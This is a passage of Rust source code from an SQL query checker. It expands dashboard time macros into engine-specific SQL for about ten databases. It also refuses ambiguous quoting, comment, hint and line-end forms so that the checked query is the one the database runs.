        _ => rest.starts_with(b"--"),
    };
    if !line {
        return Ok(None);
    }
    let end = skip_line(sql, i, engine)?;
    let hint = engine == Engine::Oracle && rest.starts_with(b"--+");
    if hint {
        plain_hint(&sql[i + 3..end], engine)?;
    }
    Ok(Some((end, hint)))
}

/// Whether `--` (ending before `next`) starts a comment. MySQL and MariaDB need a space or a
/// control character after it; the checker's parser accepts any Unicode whitespace there. Where
/// the two would disagree (a non-ASCII space) the query is refused, so the checked text is the
/// executed text.
fn line_comment_after_dashes(sql: &str, next: usize) -> Result<bool, Rejected> {
    match sql[next..].chars().next() {
        Some(c) if c.is_ascii() => Ok(c.is_ascii_whitespace() || c.is_ascii_control()),
        Some(c) if c.is_whitespace() => {
            reject("sql.dash_comment_space", "write -- comments with an ordinary space after the dashes")
        }
        _ => Ok(false),
    }
}

fn valid_variable_name(name: &str) -> bool {
    name.chars().next().is_some_and(is_ident_start) && name.chars().all(is_ident_char) && !name.starts_with("__")
}

fn scan_macro(sql: &str, start: usize, engine: Engine) -> Result<(Piece<'_>, usize), Rejected> {
    let name_end = sql[start + 1..].find(|ch: char| !is_ident_char(ch)).map_or(sql.len(), |p| start + 1 + p);
    let name = &sql[start + 1..name_end];
    let has_parens = sql[name_end..].starts_with('(');
    let empty_parens = sql[name_end..].starts_with("()");
    let simple = |piece| Ok((piece, if empty_parens { name_end + 2 } else { name_end }));
    match name {
        "__timeFrom" => simple(Piece::TimeFrom),
        "__timeTo" => simple(Piece::TimeTo),
        "__interval" => simple(Piece::Interval),
        "__interval_ms" => simple(Piece::IntervalMs),
        "__filter" => simple(Piece::Filter),
        "__timeFilter" => {
            if !has_parens {
                return reject("sql.time_filter_column", "$__timeFilter needs a column: $__timeFilter(created_at)");
            }
            let close = sql[name_end..]
                .find(')')
                .map(|p| name_end + p)
                .ok_or_else(|| Rejected::new("sql.unclosed_time_filter", "unclosed $__timeFilter("))?;
            let column = sql[name_end + 1..close].trim();
            if !is_column_reference(column, engine) {
                return reject(
                    "sql.time_filter_column",
                    "$__timeFilter takes a column name such as created_at or t.\"Zeitpunkt\"",
                );
            }
            Ok((Piece::TimeFilter(column), close + 1))
        }
        "__unixEpochFrom" => simple(Piece::UnixEpochFrom),
        "__unixEpochTo" => simple(Piece::UnixEpochTo),
        "__unixEpochNanoFrom" => simple(Piece::UnixEpochNanoFrom),
        "__unixEpochNanoTo" => simple(Piece::UnixEpochNanoTo),
        "__time" | "__timeEpoch" | "__unixEpochFilter" | "__unixEpochNanoFilter" => {
            let (args, end) = macro_args(sql, name, name_end)?;
            let [col] = args.as_slice() else {
                return Err(macro_usage(name, "(column)"));
            };
            let col = column_arg(name, col, "(column)", engine)?;
            let piece = match name {
                "__time" => Piece::TimeColumn { col, epoch: false },
                "__timeEpoch" => Piece::TimeColumn { col, epoch: true },
                "__unixEpochFilter" => Piece::UnixEpochFilter { col, nanos: false },
                _ => Piece::UnixEpochFilter { col, nanos: true },
            };
            Ok((piece, end))
        }
        "__timeGroup" | "__timeGroupAlias" => {
            let usage = "(column, interval[, fill])";
            let (args, end) = macro_args(sql, name, name_end)?;
            let (col, interval, fill) = match args.as_slice() {
                [col, interval] => (col, interval, None),
                [col, interval, fill] => (col, interval, Some(*fill)),
                _ => return Err(macro_usage(name, usage)),
            };
            let col = column_arg(name, col, usage, engine)?;
            let interval = interval_arg(name, interval)?;
            let fill = fill.map(|f| fill_arg(name, f)).transpose()?;
            Ok((Piece::TimeGroup { col, interval, fill, alias: name == "__timeGroupAlias" }, end))
        }
        "__unixEpochGroup" | "__unixEpochGroupAlias" => {
            let usage = "(column, interval)";
            let (args, end) = macro_args(sql, name, name_end)?;
            let [col, interval] = args.as_slice() else {
                return Err(macro_usage(name, usage));
            };
            let col = column_arg(name, col, usage, engine)?;
            let interval = interval_arg(name, interval)?;
            Ok((Piece::UnixEpochGroup { col, interval, alias: name == "__unixEpochGroupAlias" }, end))
        }
        other => Err(Rejected::new("sql.macro_unknown", format!("unknown macro ${other}")).with("name", other)),
    }
}

/// How a macro is written, as the answer to a call that does not fit it.
fn macro_usage(name: &str, usage: &str) -> Rejected {
    Rejected::new("sql.macro_arguments", format!("write ${name}{usage}"))
        .with("name", format!("${name}"))
        .with("usage", format!("${name}{usage}"))
}

/// The arguments of the macro `name` whose `(` is at `open`, split at the commas outside quotes
/// and brackets, and the index after its `)`.
fn macro_args<'s>(sql: &'s str, name: &str, open: usize) -> Result<(Vec<&'s str>, usize), Rejected> {
    let unclosed =
        || Rejected::new("sql.unclosed_macro", format!("${name}( is not closed")).with("name", format!("${name}"));
    if !sql[open..].starts_with('(') {
        return Err(macro_usage(name, "(...)"));
    }
    let bytes = sql.as_bytes();
    let mut args = Vec::new();
    let mut start = open + 1;
    let mut depth = 0_usize;
    let mut i = open + 1;
    while i < bytes.len() {
        match bytes[i] {
            q @ (b'\'' | b'"' | b'`') => {
                i = skip_string(bytes, i, q, false).map_err(|_| unclosed())?;
                continue;
            }
            b'[' => {
                i = skip_bracket(bytes, i).map_err(|_| unclosed())?;
                continue;
            }
            b'(' => depth += 1,
            b')' if depth == 0 => {
                args.push(sql[start..i].trim());
                return Ok((args, i + 1));
            }
            b')' => depth -= 1,
            b',' if depth == 0 => {
                args.push(sql[start..i].trim());
                start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }
    Err(unclosed())
}

fn column_arg<'s>(name: &str, col: &'s str, usage: &str, engine: Engine) -> Result<&'s str, Rejected> {
    if is_column_reference(col, engine) {
        Ok(col)
    } else {
        Err(Rejected::new(
            "sql.macro_column",
            format!("${name} takes a column name such as created_at or t.\"Zeitpunkt\": ${name}{usage}"),
        )
        .with("name", format!("${name}")))
    }
}

fn interval_arg<'s>(name: &str, arg: &'s str) -> Result<IntervalArg<'s>, Rejected> {
    let bad = || {
        Rejected::new(
            "sql.macro_interval",
            format!("${name} takes an interval such as 1h, '5m', $__interval or an interval variable, not {arg}"),
        )
        .with("name", format!("${name}"))
        .with("value", arg)
    };
    if arg == "$__interval" {
        return Ok(IntervalArg::Auto);
    }
    if let Some(var) = arg.strip_prefix("${").and_then(|v| v.strip_suffix('}')).or_else(|| arg.strip_prefix('$')) {
        return if valid_variable_name(var) { Ok(IntervalArg::Variable(var)) } else { Err(bad()) };
    }
    duration_ms(arg).map(IntervalArg::Ms).ok_or_else(bad)
}

fn fill_arg(name: &str, arg: &str) -> Result<FillMode, Rejected> {
    if arg.eq_ignore_ascii_case("null") {
        return Ok(FillMode::Null);
    }
    if arg.eq_ignore_ascii_case("previous") {
        return Ok(FillMode::Previous);
    }
    match arg.parse::<f64>() {
        Ok(v) if v.is_finite() && arg.bytes().all(|b| b.is_ascii_digit() || matches!(b, b'.' | b'-' | b'+')) => {
            Ok(FillMode::Value(v))
        }
        _ => Err(Rejected::new(
            "sql.macro_fill",
            format!("${name} fills gaps with NULL, previous or a number, not {arg}"),
        )
        .with("name", format!("${name}"))
        .with("value", arg)),
    }
}

/// The longest interval a grouping macro takes: ten years.
const MAX_GROUP_MS: i64 = 10 * 365 * 86_400_000;

/// A duration such as `30s`, `5m`, `1h`, `1d`, `1w`, `1y`, `250ms` or `'1h'` (a bare number is
/// seconds), in milliseconds; `None` for anything else, zero and more than ten years.
pub fn duration_ms(text: &str) -> Option<i64> {
    let text = text.trim();
    let text = text.strip_prefix('\'').and_then(|t| t.strip_suffix('\'')).unwrap_or(text).trim();
    let digits = text.find(|c: char| !c.is_ascii_digit()).unwrap_or(text.len());
    if digits == 0 || digits > 12 {
        return None;
    }
    let n: i64 = text[..digits].parse().ok()?;
    let unit = match &text[digits..] {
        "ms" => 1,
        "" | "s" => 1_000,
        "m" => 60_000,
        "h" => 3_600_000,
        "d" => 86_400_000,
        "w" => 7 * 86_400_000,
        "y" => 365 * 86_400_000,
        _ => return None,
    };
    n.checked_mul(unit).filter(|ms| (1..=MAX_GROUP_MS).contains(ms))
}

/// The bucket size of a grouping macro in whole seconds, at least one.
fn group_seconds(ctx: &Context<'_>, interval: &IntervalArg<'_>) -> Result<i64, Rejected> {
    let ms = match interval {
        IntervalArg::Ms(ms) => *ms,
        IntervalArg::Auto => ctx.interval_ms as i64,
        IntervalArg::Variable(name) => {
            let bad = |value: &str| {
                Rejected::new(
                    "sql.macro_interval_variable",
                    format!("variable {name} must hold an interval such as 1h to group by time, not {value}"),
                )
                .with("name", name)
                .with("value", value)
            };
            match variable(ctx, name)? {
                Value::String(s) if s == "auto" || s == "$__interval" || s == "$__auto_interval" => {
                    ctx.interval_ms as i64
                }
                Value::String(s) => duration_ms(s).ok_or_else(|| bad(s))?,
                Value::Number(n) => n.as_i64().and_then(|s| s.checked_mul(1000)).ok_or_else(|| bad(&n.to_string()))?,
                other => return Err(bad(&other.to_string())),
            }
        }
    };
    Ok((ms.clamp(1, MAX_GROUP_MS) / 1000).max(1))
}

/// The name `time` as the engine quotes an alias.
fn time_alias(engine: Engine) -> &'static str {
    match engine {
        Engine::MySql | Engine::ClickHouse | Engine::BigQuery | Engine::Databricks => "`time`",
        Engine::MsSql => "[time]",
        Engine::Postgres | Engine::Sqlite | Engine::DataFusion | Engine::Oracle | Engine::Snowflake => "\"time\"",
    }
}

/// A time column as Unix seconds. SQLite reads numbers by the rule of `$__timeFilter` (seconds,
/// or milliseconds above `SQLITE_EPOCH_MS_ABOVE`), rounded down to whole seconds also before
/// 1970, and text through `strftime`.
fn epoch_seconds(engine: Engine, col: &str) -> String {
    match engine {
        Engine::Postgres | Engine::DataFusion => format!("extract(epoch from {col})"),
        Engine::MySql => format!("UNIX_TIMESTAMP({col})"),
        Engine::MsSql => format!("DATEDIFF_BIG(second, '1970-01-01', {col})"),
        Engine::Sqlite => {
            let seconds =
                format!("(CASE WHEN abs({col}) > {SQLITE_EPOCH_MS_ABOVE} THEN {col} / 1000.0 ELSE {col} END)");
            // CAST cuts toward zero; one less where that rounded a value below zero up.
            format!(
                "(CASE WHEN typeof({col}) IN ('integer', 'real') \
                 THEN (CAST({seconds} AS INTEGER) - ({seconds} < CAST({seconds} AS INTEGER))) \
                 ELSE CAST(strftime('%s', {col}) AS INTEGER) END)"
            )
        }
        Engine::ClickHouse => format!("toUnixTimestamp({col})"),
        Engine::Oracle => format!("ROUND((CAST({col} AS DATE) - DATE '1970-01-01') * 86400)"),
        Engine::BigQuery => format!("UNIX_SECONDS({col})"),
        Engine::Snowflake => format!("DATE_PART(EPOCH_SECOND, {col})"),
        Engine::Databricks => format!("unix_timestamp({col})"),
    }
}

/// The start of the `seconds`-long bucket holding a time column, counted from 1970-01-01 UTC, as
/// the engine's time type (SQLite: text `YYYY-MM-DD HH:MM:SS`, which `$__timeFilter` reads).
fn time_group(engine: Engine, col: &str, seconds: i64) -> String {
    let s = seconds;
    match engine {
        Engine::Postgres => format!("to_timestamp(floor(extract(epoch from {col}) / {s}) * {s})"),
        Engine::DataFusion => format!("date_bin(INTERVAL '{s} seconds', {col}, TIMESTAMP '1970-01-01T00:00:00Z')"),
        Engine::MySql => format!("FROM_UNIXTIME(FLOOR(UNIX_TIMESTAMP({col}) / {s}) * {s})"),
        Engine::MsSql => {
            // DATEADD takes an int, so the seconds since 1970 are added as days and seconds.
            // FLOOR, not integer division, so times before 1970 fall into the bucket before.
            let bucket =
                format!("CAST(FLOOR(CAST(DATEDIFF_BIG(second, '1970-01-01', {col}) AS float) / {s}) * {s} AS bigint)");
            format!(
                "DATEADD(second, CAST({bucket} % 86400 AS int), \
                 DATEADD(day, CAST({bucket} / 86400 AS int), CAST('1970-01-01' AS datetime2)))"
            )
        }
        Engine::Sqlite => format!("datetime({}, 'unixepoch')", sqlite_floor(&epoch_seconds(engine, col), s)),
        Engine::ClickHouse => format!("toDateTime(intDiv(toUnixTimestamp({col}), {s}) * {s}, 'UTC')"),
        Engine::Oracle => {
            format!("CAST(DATE '1970-01-01' + FLOOR({} / {s}) * {s} / 86400 AS TIMESTAMP)", epoch_seconds(engine, col))
        }
        Engine::BigQuery => format!("TIMESTAMP_SECONDS(CAST(FLOOR(UNIX_SECONDS({col}) / {s}) * {s} AS INT64))"),
        Engine::Snowflake => format!("TIME_SLICE({col}, {s}, 'SECOND')"),
        Engine::Databricks => format!("timestamp_seconds(floor(unix_timestamp({col}) / {s}) * {s})"),
    }
}

/// An integer expression rounded down to a multiple of `s`, also below zero: SQLite's `/` cuts
/// toward zero, and `floor()` exists only in builds with the math functions.
fn sqlite_floor(x: &str, s: i64) -> String {
    format!("({x} - (({x} % {s}) + {s}) % {s})")
}

/// The start of the `seconds`-long bucket holding a Unix seconds column, as Unix seconds.
fn unix_epoch_group(engine: Engine, col: &str, seconds: i64) -> String {
    let s = seconds;
    match engine {
        Engine::ClickHouse => format!("intDiv({col}, {s}) * {s}"),
        Engine::Sqlite => sqlite_floor(&format!("CAST({col} AS INTEGER)"), s),
        Engine::BigQuery => format!("CAST(FLOOR({col} / {s}) * {s} AS INT64)"),
        Engine::Postgres
        | Engine::DataFusion
        | Engine::MySql
        | Engine::MsSql
        | Engine::Oracle
        | Engine::Snowflake
        | Engine::Databricks => format!("FLOOR({col} / {s}) * {s}"),
    }
}

/// `col`, `t.col`, and names quoted as the engine quotes names: `"Quoted Col"` (PostgreSQL,
/// SQLite, SQL Server, ClickHouse, Oracle, Snowflake, InfluxDB), `` `col` `` (MySQL, SQLite,
/// ClickHouse, BigQuery, Databricks), `[col]` (SQL Server, SQLite): dotted identifiers, nothing
/// else. A quote the engine reads otherwise (a backtick in PostgreSQL is no quote, double quotes
/// make a string in MySQL) and a backslash, which some engines read as an escape inside quoted
/// names, are refused, so the macro's text is exactly the name the engine reads.
fn is_column_reference(s: &str, engine: Engine) -> bool {
    let (double, backtick, bracket) = match engine {
        Engine::Postgres | Engine::DataFusion | Engine::Oracle | Engine::Snowflake => (true, false, false),
        Engine::MySql | Engine::BigQuery | Engine::Databricks => (false, true, false),
        Engine::ClickHouse => (true, true, false),
        Engine::MsSql => (true, false, true),
        Engine::Sqlite => (true, true, true),
    };
    !s.is_empty()
        && s.split('.').all(|part| {
            let p = part.trim();
            let quoted = |allowed: bool, open: char, close: char| {
                allowed
                    && p.len() >= 2
                    && p.starts_with(open)
                    && p.ends_with(close)
                    && !p[1..p.len() - 1].contains([open, close, '\\'])
                    && !p[1..p.len() - 1].is_empty()
            };
            (p.chars().next().is_some_and(is_ident_start) && p.chars().all(is_ident_char))
                || quoted(double, '"', '"')
                || quoted(backtick, '`', '`')
                || quoted(bracket, '[', ']')
        })
}

/// The index after a ClickHouse name in backticks or double quotes at `start`; a backslash in it
/// is refused. A doubled quote is an escaped quote, as in the other engines.
fn skip_clickhouse_name(bytes: &[u8], start: usize) -> Result<usize, Rejected> {
    let end = skip_string(bytes, start, bytes[start], false)?;
    if bytes[start..end].contains(&b'\\') {
        return reject("sql.identifier_backslash", "quoted names may not contain a backslash");
    }
    Ok(end)
}

/// `NEXTVAL` or `CURRVAL`, in any case.
fn oracle_sequence_word(word: &str) -> bool {
    word.eq_ignore_ascii_case("nextval") || word.eq_ignore_ascii_case("currval")
}

/// A character of an Oracle name after its first: letters, digits, `_`, `$` and `#`.
fn oracle_name_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$' | b'#')
}

/// A string or a quoted name in the text of a query, from its first quote (or `$`) to its end; a
/// prefix (`N'...'`) does not count.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct Quoted {
    start: usize,
    end: usize,
    name: bool,
}

/// The string or quoted name read before: where it ends, and whether PostgreSQL reads a string in
/// one of the next lines as its continuation, with the same prefix.
#[derive(Clone, Copy, Default)]
struct Before {
    end: usize,
    prefixed: bool,
}

/// What a string's prefix makes of it.
#[derive(Clone, Copy, PartialEq)]
enum Prefix {
    /// Ordinary text, also as `N'...'`.
    Text,
    /// `E'...'`: text with backslash escapes.
    Escape,
    /// `r'...'`, `br'...'`, `rb'...'`: text without escapes.
    Raw,
    /// BigQuery's `b'...'`: bytes with backslash escapes.
    Bytes,
    /// `b'0101'`: binary digits.
    Bits,
    /// `x'1F'`: hexadecimal digits.
    Hex,
}

/// The string or quoted name that starts at `i`. Each engine has the forms it reads itself; a form
/// it does not know, or one that readers of SQL end at different places, is refused.
fn quoted_at(sql: &str, i: usize, engine: Engine, before: &mut Before) -> Result<Option<Quoted>, Rejected> {
    use Engine::{BigQuery, ClickHouse, DataFusion, Databricks, MsSql, MySql, Oracle, Postgres, Sqlite};
    let bytes = sql.as_bytes();
    let postgres = matches!(engine, Postgres | DataFusion);
    let quote = bytes[i];
    let mut prefixed = false;
    let (end, name) = match quote {
        b'"' if !matches!(engine, MySql | BigQuery | Databricks) => {
            let end = match engine {
                // ClickHouse reads backslash escapes inside quoted names, the checker's parser does
                // not, so the two could end a name at different places: no backslash in them.
                ClickHouse => skip_clickhouse_name(bytes, i)?,
                // A quoted Oracle name cannot hold a double quote.
                Oracle => skip_undoubled(bytes, i, false)?,
                _ => skip_string(bytes, i, quote, false)?,
            };
            (end, true)
        }
        b'\'' | b'"' => {
            let prefix = string_prefix(bytes, i, before.end, engine)?;
            // PostgreSQL goes on with `E'a'` in the string of the next line, escapes included.
            if postgres && before.prefixed && sql[before.end..i].trim().is_empty() {
                return reject("sql.quote_continued", "join strings after E'...', B'...' or X'...' with ||");
            }
            prefixed = matches!(prefix, Prefix::Escape | Prefix::Bits | Prefix::Hex);
            (string_end(bytes, i, engine, prefix)?, false)
        }
        b'`' => match engine {
            BigQuery => (skip_bigquery_name(bytes, i)?, true),
            ClickHouse | Databricks => (skip_clickhouse_name(bytes, i)?, true),
            MySql | Sqlite => (skip_string(bytes, i, quote, false)?, true),
            _ => return Ok(None),
        },
        b'[' if matches!(engine, MsSql | Sqlite) => {
            let end = skip_bracket(bytes, i)?;
            // SQLite ends a name at the first `]`; only SQL Server doubles it.
            if engine == Sqlite && bytes[i..end - 1].contains(&b']') {
                return quote_doubled();
            }
            (end, true)
        }
        b'$' if postgres => {
            // `a$b` is one name.
            if i > before.end && name_byte(bytes[i - 1], engine) {
                return reject("sql.dollar_in_name", "a $ directly after a name is not allowed; leave a space");
            }
            if engine == DataFusion && bytes.get(i + 1) == Some(&b'$') {
                return reject_dollar();
            }
            match dollar_quote_end(sql, i)? {
                Some(end) if engine == Postgres => (end, false),
                _ => return Ok(None),
            }
        }
        // MySQL 8.4 reads `$$...$$` and `$tag$...$tag$` as strings, the checker's parser as names. Only
        // Kalzit's own `$name`, `${name}` and `$__` macros start with a `$`; inside a name it stays.
        b'$' if engine == MySql && (i == before.end || !name_byte(bytes[i - 1], engine)) => {
            let next = bytes.get(i + 1).map(|b| *b as char);
            return if next.is_some_and(|c| c == '{' || is_ident_start(c)) { Ok(None) } else { reject_dollar() };
        }
        // ClickHouse reads curly quotes as quotes.
        0xE2 if engine == ClickHouse && (sql[i..].starts_with('\u{2018}') || sql[i..].starts_with('\u{201c}')) => {
            return quote_form();
        }
        // U&"..." and U&'...' spell names and text with escapes the checker would not decode, so a
        // forbidden function could hide behind them.
        b'U' | b'u' if postgres && matches!(bytes.get(i + 1..i + 3), Some(b"&\"" | b"&'")) => {
            return reject(
                "sql.unicode_escape",
                "Unicode-escaped names and strings (U&\"...\", U&'...') are not allowed",
            );
        }
        _ => return Ok(None),
    };
    *before = Before { end, prefixed };
    Ok(Some(Quoted { start: i, end, name }))
}

/// The prefix of the string at `quote`: the word directly before it, if it is a single letter or
/// one of `nq`, `br` and `rb`; longer words (`DATE'2026-01-31'`) are no prefix. `from` is the end of
/// the string or name before. A prefix the engine does not know is refused.
fn string_prefix(bytes: &[u8], quote: usize, from: usize, engine: Engine) -> Result<Prefix, Rejected> {
    use Engine::{BigQuery, ClickHouse, DataFusion, Databricks, MsSql, MySql, Oracle, Postgres, Snowflake, Sqlite};
    let start = (from..quote).rev().take_while(|at| name_byte(bytes[*at], engine)).last().unwrap_or(quote);
    let word = bytes[start..quote].to_ascii_lowercase();
    let (Some(first), Some(last)) = (word.first(), word.last()) else {
        return Ok(Prefix::Text);
    };
    // `1e'...'`: some versions read the number 1 and `e'...'`, others one word.
    if (first.is_ascii_digit() || *first == b'$') && last.is_ascii_alphabetic() {
        return quote_form();
    }
    if !matches!(word.as_slice(), [b'a'..=b'z'] | b"nq" | b"br" | b"rb") {
        return Ok(Prefix::Text);
    }
    let double = bytes[quote] == b'"';
    Ok(match (engine, word.as_slice()) {
        (BigQuery, b"b") => Prefix::Bytes,
        (BigQuery, b"r" | b"br" | b"rb") | (Databricks, b"r") => Prefix::Raw,
        (Databricks, b"x") => Prefix::Hex,
        _ if double => return quote_form(),
        // SQL Server takes the capital letter only.
        (MsSql, b"n") if bytes[quote - 1] == b'N' => Prefix::Text,
        (Postgres | DataFusion | MySql | Oracle, b"n") => Prefix::Text,
        (Postgres | DataFusion, b"e") => Prefix::Escape,
        (Postgres | MySql | ClickHouse, b"b") => Prefix::Bits,
        (Postgres | DataFusion | MySql | Sqlite | ClickHouse | Snowflake, b"x") => Prefix::Hex,
        // q'[...]' strings end at a delimiter the scanner would have to agree on with Oracle.
        (Oracle, b"q" | b"nq") => {
            return reject("sql.quote_delimited_string", "q'...' strings are not allowed; write strings in ''");
        }
        _ => return quote_form(),
    })
}

/// Whether a byte belongs to a name without quotes, after its first.
fn name_byte(b: u8, engine: Engine) -> bool {
    match b {
        b'$' => !engine.strict_dollar(),
        b'#' => matches!(engine, Engine::MsSql | Engine::Oracle),
        b'@' => engine == Engine::MsSql,
        _ if b.is_ascii() => is_ident_char(b as char),
        _ => !engine.strict_dollar(),
    }
}

/// The index after the string at `start`.
fn string_end(bytes: &[u8], start: usize, engine: Engine, prefix: Prefix) -> Result<usize, Rejected> {
    use Engine::{BigQuery, ClickHouse, Databricks, MySql, Snowflake};
    let quote = bytes[start];
    let digit: fn(&u8) -> bool = match prefix {
        Prefix::Raw => return skip_raw_string(bytes, start),
        Prefix::Bits => |b: &u8| matches!(b, b'0' | b'1'),
        Prefix::Hex => |b: &u8| b.is_ascii_hexdigit(),
        Prefix::Text | Prefix::Escape | Prefix::Bytes => {
            let end = if engine == BigQuery && bytes[start..].starts_with(&[quote; 3]) {
                skip_triple_quoted(bytes, start)?
            } else if engine == BigQuery {
                // BigQuery reads `'a''b'` as two strings.
                skip_undoubled(bytes, start, true)?
            } else {
                let escapes = matches!(engine, MySql | ClickHouse | Snowflake | Databricks);
                skip_string(bytes, start, quote, escapes || prefix == Prefix::Escape)?
            };
            // The checker's parser reads no escapes in bytes.
            if prefix == Prefix::Bytes && bytes[start..end].contains(&b'\\') {
                return quote_form();
            }
            return Ok(end);
        }
    };
    let end = skip_undoubled(bytes, start, false)?;
    if bytes[start + 1..end - 1].iter().all(digit) { Ok(end) } else { quote_form() }
}

/// The index after a string or name at `start` in which a doubled quote has no meaning, so one is
/// refused.
fn skip_undoubled(bytes: &[u8], start: usize, backslash: bool) -> Result<usize, Rejected> {
    let mut i = start + 1;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' if backslash => i += 2,
            q if q == bytes[start] => {
                return if bytes.get(i + 1) == Some(&q) { quote_doubled() } else { Ok(i + 1) };
            }
            _ => i += 1,
        }
    }
    reject("sql.unclosed_quote", "unclosed quote")
}

fn quote_doubled<T>() -> Result<T, Rejected> {
    reject("sql.quote_doubled", "a doubled quote does not stand for a quote here")
}

fn quote_form<T>() -> Result<T, Rejected> {
    reject("sql.quote_form", "this way to write a string or quoted name is not supported; write strings as '...'")
}

/// The index after a raw string at `start`. A backslash in it is refused: the engines and the
/// checker's parser disagree on whether `\'` ends one. Raw triple-quoted strings are refused.
fn skip_raw_string(bytes: &[u8], start: usize) -> Result<usize, Rejected> {
    let quote = bytes[start];
    if bytes[start..].starts_with(&[quote, quote, quote]) {
        return reject("sql.raw_string", "raw strings with a backslash or in triple quotes are not allowed");
    }
    let end = bytes[start + 1..]
        .iter()
        .position(|b| *b == quote)
        .map(|p| start + 1 + p)
        .ok_or_else(|| Rejected::new("sql.unclosed_quote", "unclosed quote"))?;
    if bytes[start..end].contains(&b'\\') {
        return reject("sql.raw_string", "raw strings with a backslash or in triple quotes are not allowed");
    }
    Ok(end + 1)
}

/// The index after a BigQuery triple-quoted string (`'''...'''` or `"""..."""`) at `start`,
/// with backslash escapes.
fn skip_triple_quoted(bytes: &[u8], start: usize) -> Result<usize, Rejected> {
    let quote = bytes[start];
    let mut i = start + 3;
    while i < bytes.len() {
        if bytes[i] == b'\\' {
            i += 2;
        } else if bytes[i..].starts_with(&[quote, quote, quote]) {
            return Ok(i + 3);
        } else {
            i += 1;
        }
    }
    reject("sql.unclosed_quote", "unclosed quote")
}

/// The index after a BigQuery name in backticks at `start`. BigQuery reads backslash escapes in
/// it and no doubled backticks, so a name with a backslash is refused and the first backtick ends
/// it.
fn skip_bigquery_name(bytes: &[u8], start: usize) -> Result<usize, Rejected> {
    let end = bytes[start + 1..]
        .iter()
        .position(|b| *b == b'`')
        .map(|p| start + 1 + p)
        .ok_or_else(|| Rejected::new("sql.unclosed_quote", "unclosed quote"))?;
    if bytes[start..end].contains(&b'\\') {
        return reject("sql.identifier_backslash", "quoted names may not contain a backslash");
    }
    Ok(end + 1)
}

fn reject_dollar<T>() -> Result<T, Rejected> {
    reject("sql.dollar_quote", "a $ is allowed only in $name, ${name} and $__ macros; write strings in single quotes")
}

/// `{name:` at `i`: a ClickHouse query parameter.
fn clickhouse_parameter_at(sql: &str, i: usize) -> bool {
    let rest = sql[i + 1..].trim_start();
    let len = rest.find(|c: char| !is_ident_char(c)).unwrap_or(rest.len());
    len > 0 && rest.starts_with(is_ident_start) && rest[len..].trim_start().starts_with(':')
}

/// The index after a quoted string or identifier; the quote doubled is an escaped quote.
fn skip_string(bytes: &[u8], start: usize, quote: u8, backslash: bool) -> Result<usize, Rejected> {
    let mut i = start + 1;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' if backslash => i += 2,
            q if q == quote => {
                if bytes.get(i + 1) == Some(&quote) {
                    i += 2;
                } else {
                    return Ok(i + 1);
                }
            }
            _ => i += 1,
        }
    }
    reject("sql.unclosed_quote", "unclosed quote")
}

fn skip_bracket(bytes: &[u8], start: usize) -> Result<usize, Rejected> {
    let mut i = start + 1;
    while i < bytes.len() {
        if bytes[i] == b']' {
            if bytes.get(i + 1) == Some(&b']') {
                i += 2;
                continue;
            }
            return Ok(i + 1);
        }
        i += 1;
    }
    reject("sql.unclosed_bracket", "unclosed [")
}

/// Characters that end a line for some readers of SQL and not for others. A comment up to the end
/// of its line has none of them, so everyone agrees on where it ends: at `\n` or `\r\n`.
const OTHER_LINE_ENDS: [char; 6] = ['\r', '\u{b}', '\u{c}', '\u{85}', '\u{2028}', '\u{2029}'];

fn line_end<T>() -> Result<T, Rejected> {
    reject(
        "sql.line_end",
        "end each line with an ordinary line break; the query has another line-end character or a comment that ends \
         in a backslash",
    )
}

/// The index after the comment at `start`, which goes to the end of its line.
fn skip_line(sql: &str, start: usize, engine: Engine) -> Result<usize, Rejected> {
    let Some(len) = sql[start..].find('\n') else {
        return if sql[start..].contains(OTHER_LINE_ENDS) { line_end() } else { Ok(sql.len()) };
    };
    let comment = &sql[start..start + len];
    let comment = comment.strip_suffix('\r').unwrap_or(comment);
    // Databricks goes on with the comment in the next line after a backslash.
    if comment.contains(OTHER_LINE_ENDS) || (engine == Engine::Databricks && comment.ends_with('\\')) {
        return line_end();
    }
    Ok(start + len + 1)
}

/// PostgreSQL and SQL Server nest block comments; MySQL and SQLite end at the first `*/`.
fn skip_block_comment(bytes: &[u8], start: usize, nested: bool) -> Result<usize, Rejected> {
    let mut depth = 0;
    let mut i = start;
    while i + 1 < bytes.len() {
        if bytes[i] == b'/' && bytes[i + 1] == b'*' {
            depth += 1;
            i += 2;
            if !nested && depth > 1 {
                depth = 1;
            }
        } else if bytes[i] == b'*' && bytes[i + 1] == b'/' {
            depth -= 1;
            i += 2;
            if depth == 0 {
                return Ok(i);
            }
        } else {
            i += 1;
        }
    }
    reject("sql.unclosed_comment", "unclosed comment")
}

/// The index after the first `*/` of the comment at `start`.
fn first_block_end(sql: &str, start: usize) -> Result<usize, Rejected> {
    match sql[start + 2..].find("*/") {
        Some(len) => Ok(start + 2 + len + 2),
        None => reject("sql.unclosed_comment", "unclosed comment"),
    }
}

/// A hint holds names, numbers and `. , = ( )`, on MySQL and Oracle also `@ $ #` (`t@qb`,
/// `@SEL$1`). For PostgreSQL it is an ordinary comment, which an extension reads: anything but
/// another comment and unusual line ends.
fn plain_hint(content: &str, engine: Engine) -> Result<(), Rejected> {
    let content = content.replace("\r\n", "\n");
    let names = matches!(engine, Engine::MySql | Engine::Oracle);
    let plain = |c: char| match c {
        '_' | '.' | ',' | '=' | '(' | ')' | ' ' | '\t' | '\n' => true,
        '@' | '$' | '#' => names,
        _ => c.is_alphanumeric(),
    };
    let fine = match engine {
        Engine::Postgres => !content.contains("/*") && !content.ends_with('/') && !content.contains(OTHER_LINE_ENDS),
        _ => content.chars().all(plain),
    };
    if fine {
        return Ok(());
    }
    let message = "the hint (/*+ ... */) holds a sign that is not allowed in it";
    match engine {
        Engine::Postgres => reject("sql.hint_comment", message),
        _ if names => reject("sql.hint_signs", message),
        _ => reject("sql.hint_content", message),
    }
}

/// A comment as it is sent: a space for each character and the line breaks, so what stands behind
/// it keeps its place.
fn blank(comment: &str, out: &mut String) {
    let mut chars = comment.chars().peekable();
    while let Some(c) = chars.next() {
        let line_break = c == '\n' || (c == '\r' && chars.peek() == Some(&'\n'));
        out.push(if line_break { c } else { ' ' });
    }
}

/// `$$...$$` or `$tag$...$tag$`; `None` when the `$` does not open a dollar-quoted string.
fn dollar_quote_end(sql: &str, start: usize) -> Result<Option<usize>, Rejected> {
    let rest = &sql[start + 1..];
